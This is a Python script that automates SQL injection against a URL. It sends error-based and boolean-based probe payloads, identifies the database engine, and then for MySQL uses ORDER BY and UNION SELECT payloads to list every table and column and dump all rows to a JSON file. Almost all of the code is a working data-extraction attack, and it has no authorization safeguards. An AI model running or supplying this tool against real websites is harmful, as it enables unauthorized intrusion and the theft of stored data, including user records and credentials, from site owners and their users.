#!/usr/bin/env python3
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import argparse
import requests
import json
import os
import re

# default http method, overwrite with -O
REQUEST_METHOD = "GET"

db_signature = {
    'MySQL': ["You have an error in your SQL syntax"],
    'SQLite': ["unrecognized token:", "SQLite3::query", "SQLite error", "SQLITE_ERROR"],
    'Oracle': ["ORA-00933: SQL command not properly ended", "ORA-01756"],
    'Microsoft SQL Server': ["Unclosed quotation mark after the character string", "System.Data.OleDb.OleDbException"]
}

def to_hex(text):
    return "0x" + text.encode().hex()

#Params from the url
def get_params(url):
    parsed = urlparse(url) #return scheme, host, path, query
    params  = parse_qs(parsed.query) #text after '?', parse values and put them in a dict
    return params

#inject the payload into one parameter and send the request as GET or POST
#GET: payload goes in the query string / POST: parameters go in the body
def send(url, param, payload):
    parsed = urlparse(url)
    params = {key: values[0] for key, values in parse_qs(parsed.query).items()}
    params[param] = payload
    try:
        if REQUEST_METHOD == "POST":
            target = urlunparse(parsed._replace(query=""))
            return requests.post(target, data=params, timeout=10)
        target = urlunparse(parsed._replace(query=urlencode(params)))
        return requests.get(target, timeout=10)
    except requests.RequestException as e:
        print(f"Request failed: {e}")
        return None

def detect_error_based(url):
    findings = []
    params = get_params(url)
    for param in params:
        for payload in ("'", "\"", "'))", "')) -- -"):
            response = send(url, param, payload)
            if response is None:
                continue
            body = response.text.lower()
            for engine, signatures in db_signature.items():
                for sign in signatures:
                    if sign.lower() in body:
                        findings.append({"param": param, "payload": "'", "method": "error-based","engine": engine, "signature":sign})
                        return findings
    return findings

def detect_boolean_based(url):
    findings = []
    params = get_params(url)
    for param in params:
        original = params[param][0]
        r_true = send(url, param, original + "' AND '1'='1")
        r_false = send(url, param, original + "' AND '1'='2")
        if r_true is None or r_false is None:
            continue
        if len(r_true.text) != len(r_false.text):
            findings.append({
                "param": param,
                "payload": "' AND '1'='1  /  ' AND '1'='2",
                "method": "boolean-based",
                "true_len": len(r_true.text),
                "false_len": len(r_false.text),
            })
    return findings

def union_extract(url, param, ncols, visible_col, expression):
    marked = f"CONCAT('<<<',{expression},'>>>')"
    cols = [marked if i == visible_col else "NULL" for i in range(1, ncols + 1)]
    payload = "-1' UNION SELECT " + ",".join(cols) + "-- -"
    response = send(url, param, payload)
    if response is None:
        return []
    return re.findall(r"<<<(.*?)>>>", response.text, re.DOTALL)

def list_tables(url, param, ncols, vis):
    raw = union_value(url, param, ncols, vis,
        "(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables "
        "WHERE table_schema=database())")
    return raw.split(",") if raw else []


def list_columns(url, param, ncols, vis, table):
    raw = union_value(url, param, ncols, vis,
        "(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns "
        f"WHERE table_schema=database() AND table_name={to_hex(table)})")
    return raw.split(",") if raw else []

def find_visible_column(url, param, ncols):
    markers = [f"'MARK{i}'" for i in range(1, ncols + 1)]
    payload = "-1' UNION SELECT " + ",".join(markers) + "-- -" #-1 for the user id so the query returns zero leaving only the union row
    response = send(url, param, payload)
    if response is None:
        return None
    for i in range(1, ncols + 1):
        if f"MARK{i}" in response.text:
            return i
    return None

def find_column_count(url, param, max_cols=20):
    original = get_params(url)[param][0]
    for n in range(1, max_cols + 1):
        payload = f"{original}' ORDER BY {n}-- -"
        response = send(url, param, payload)
        if response is None:
            return None
        if "unknown column" in response.text.lower():
            return n - 1
    return None

def union_value(url, param, ncols, vis, expression):
    results = union_extract(url, param, ncols, vis, expression)
    return results[0] if results else None #return is nothing came back

def dump_table(url, param, ncols, vis, table, columns):
    col_expr = ",".join(columns)
    raw = union_value(url, param, ncols, vis,
        f"(SELECT GROUP_CONCAT(CONCAT_WS(0x7c,{col_expr}) SEPARATOR 0x0a) FROM {table})")
    return raw.split("\n") if raw else []


def dump_database(url, param, ncols, vis):
    result = {
        "dbms": "MySQL",
        "version": union_value(url, param, ncols, vis, "version()"),
        "database": union_value(url, param, ncols, vis, "database()"),
        "tables": {},
    }
    for table in list_tables(url, param, ncols, vis):
        columns = list_columns(url, param, ncols, vis, table)
        rows = dump_table(url, param, ncols, vis, table, columns)
        result["tables"][table] = {"columns": columns, "rows": rows}
    return result

def save_findings(storage_file, record):
    try:
        with open(storage_file) as f:
            existing = json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        existing = []
    existing.append(record)
    with open(storage_file, "w") as f:
        json.dump(existing, f, indent=2)

def test_injection(url, method, storage_file):
    global REQUEST_METHOD
    REQUEST_METHOD = method
    print(f"[*] Testing {url} [{method}]")
    findings = detect_error_based(url) + detect_boolean_based(url)
    if not findings:
        print("[-] No SQL injection detected.")
        return

    for f in findings:
        extra = f" -> {f['engine']}" if "engine" in f else ""
        print(f"[+] VULNERABLE param '{f['param']}' via {f['method']}{extra}")

    vuln_param = findings[0]["param"]
    engine = "unknown"
    for f in findings:
        if "engine" in f:
            engine = f["engine"]
            break

    data = {}
    if engine == "MySQL":
        ncols = find_column_count(url, vuln_param)
        vis = find_visible_column(url, vuln_param, ncols)
        if ncols and vis:
            data = dump_database(url, vuln_param, ncols, vis)

    if data:
        print(f"[*] {data['dbms']} | version {data['version']} | database {data['database']}")
        for t, info in data["tables"].items():
            print(f"    - {t} ({len(info['rows'])} rows): {', '.join(info['columns'])}")

    record = {
        "url": url,
        "method": method,
        "vulnerable_parameter": vuln_param,
        "engine": engine,
        "findings": findings,
        "data": data,
    }
    save_findings(storage_file, record)
    print(f"[*] {len(findings)} finding(s) saved to {storage_file}")


def parse_arguments():
    parser = argparse.ArgumentParser('Perform blind sql injection on url')
    parser.add_argument('URL', type=str, help='URL to test for injection')
    parser.add_argument('-X', type=str, default='GET',help='Request type used(GET/POST)')
    parser.add_argument('-o', default='data.json')
    args = parser.parse_args()
    if args.X not in ('GET','POST'):
        parser.error('Unsupported request type')
    return args

def main():
    try:
        args = parse_arguments()
        if not os.path.exists(args.o):
            with open(args.o, 'w') as f:
                json.dump([], f)
        test_injection(args.URL, args.X, args.o)
    except Exception as e:
        print(f'Exception caught: {e}')

if __name__ == '__main__':
    main()
